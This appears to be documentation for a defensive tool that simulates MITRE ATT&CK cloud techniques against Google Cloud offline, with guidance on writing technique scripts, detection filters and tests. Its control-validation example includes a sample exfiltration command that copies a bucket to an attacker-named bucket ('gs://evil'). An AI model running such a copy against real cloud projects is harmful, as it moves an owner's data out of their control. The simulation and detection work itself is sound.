# Simulation and testing

Every script in this repository can run **offline** in simulation mode: no
Google Cloud project, credentials or network access is needed. This is how
the test suite (and CI) exercises every MITRE ATT&CK IaaS technique on
every commit.

## Enabling simulation mode

```bash
export FORCE_SIMULATE=true      # or SIMULATE_GCP=true
./orchestrate.sh                # scenarios + all technique simulations
./scripts/mappings/T1098_004_ssh_authorized_keys.sh   # or a single technique
```

## How it works

`scripts/common.sh` wraps every cloud call:

| Wrapper | Real mode | Simulation mode |
|---|---|---|
| `run_gcloud …` | `gcloud …` | `scripts/gcp_simulator.py gcloud …` |
| `run_gsutil …` | `gsutil …` | `scripts/gcp_simulator.py gsutil …` |
| `run_cmd <tool> …` (curl, ssh, bq, nmap, …) | the tool | simulated response, nothing leaves the machine |
| `sim_sleep N` | `sleep N` (IAM / log propagation) | no-op |

`gcp_simulator.py` is a **stateful** model of the CLIs, not a stub that
always succeeds:

* **Resources persist** for the run (`SIM_STATE_DIR`). A stopped instance
  reports `TERMINATED`, a deleted service account disappears from `list`, an
  uploaded object can be downloaded again, and IAM bindings show up in
  `get-iam-policy`. Each script's *validation* phase observes what its
  *setup* and *execution* phases did.
* **Organization Policies are enforced.** After `org-policies set-policy`,
  the simulator blocks what the real constraint blocks, for example
  `iam.disableServiceAccountKeyCreation`, `compute.vmExternalIpAccess`,
  `gcp.resourceLocations`, `compute.restrictCloudNATUsage`,
  `compute.requireOsLogin`, `storage.publicAccessPrevention`,
  `iam.allowedPolicyMemberDomains`, `compute.trustedImageProjects`,
  `iam.workloadIdentityPoolProviders` and `compute.disableSerialPortAccess`.
* **VPC Service Controls** perimeters block copies to buckets outside them.
* **Telemetry is realistic.** Every call appends a Cloud-Audit-Log-shaped
  event (`methodName`, principal, project, resource, status) to
  `AUDIT_LOG_FILE`, attributed to the MITRE technique being exercised. The
  technique is derived from the script name, for example
  `T1078_004_cloud_accounts.sh` → `T1078.004`. `logging read` answers from
  this log, so telemetry validation queries return what the simulation did.
* Local-only commands (`config`, `auth list`) leave no audit trail, just
  like the real CLI.

## Writing a technique simulation

1. Create `scripts/mappings/T<id>_<sub>_<slug>.sh` (executable) that starts with:

   ```bash
   #!/usr/bin/env bash
   source "$(dirname "$0")/../common.sh"
   # MITRE ATT&CK Mapping Script
   # Technique: T1234.001 - Name
   ```

2. Follow the phases: prevention check (`run_gcloud org-policies describe …`),
   detection (`query_scc_findings`, which reads the technique's SCC categories
   from the manifest), then **setup → execution → validation → teardown**.
   In validation, call `query_technique_telemetry`: it reads the audit log
   entries the technique's detections match, with the filter taken from the
   manifest, so the query can't drift from the detections. If the attack
   can't be executed from the CLI, say so in the script and don't fake it
   (see `T1110_brute_force.sh`).
3. Call cloud tools only through `run_gcloud` / `run_gsutil` / `run_cmd`, wait
   with `sim_sleep`, and build unique names with `random_suffix` (never
   `tr </dev/urandom | head`, which dies with SIGPIPE under `pipefail`).
4. Add the technique to `static/mitre/gcp-coverage-manifest.json` with its
   prevention, detection and telemetry, then run `make artifacts`. Every
   technique needs a detection: an SCC category, or (where no built-in
   detector exists) a custom one written as a Cloud Logging filter:

   ```json
   {"type": "custom", "id": "mass_instance_deletion", "engine": "log_threshold",
    "title": "Several VM instances deleted by one principal", "severity": "CRITICAL",
    "filter": "protoPayload.methodName=~\"^(v1|beta).compute.instances.delete$\"",
    "threshold": {"count": 3, "window_seconds": 600,
                  "group_by": "protoPayload.authenticationInfo.principalEmail"}}
   ```

   `engine` is `log_match` (alert on every matching entry) or `log_threshold`.
   Filters use the subset in `scripts/logging_filter.py` (`=`, `:`, `=~`,
   numeric comparisons, `AND`/`OR`/`NOT`). The tests require the filter to
   match what your simulation logs. If the logs it reads can't be produced
   from the CLI, mark the detection `"simulated": false` and the telemetry
   `"reproducible": false` (with a `note`), and add sample log entries to
   `tests/test_detection_exports.py`. `gcloud compute ssh --command=…` logs the
   command as a guest `auditd` entry, for guest-level detections.

## Control validation (default vs. secure)

Attack scripts assert outcomes instead of just running commands:

```bash
expect_allowed "copy bucket to attacker project" run_gsutil cp -r gs://a gs://evil   # default project
expect_blocked "copy bucket to attacker project" run_gsutil cp -r gs://a gs://evil   # secure project
finish_controls   # exit 1 if any control did not behave as expected
```

Results go to `logs/control_results.json` and appear on the dashboard.

## Testing

```bash
python -m pip install -r requirements-dev.txt
make test            # pytest with a coverage gate, runs in parallel
make lint            # bash -n + shellcheck
make validate        # coverage manifest checks
make verify-telemetry  # every simulation emits the telemetry its detection needs
```

The suite **fails if any test is skipped or marked xfail**. CI
(`.github/workflows/tests.yml`) runs all of it on every push and pull request.
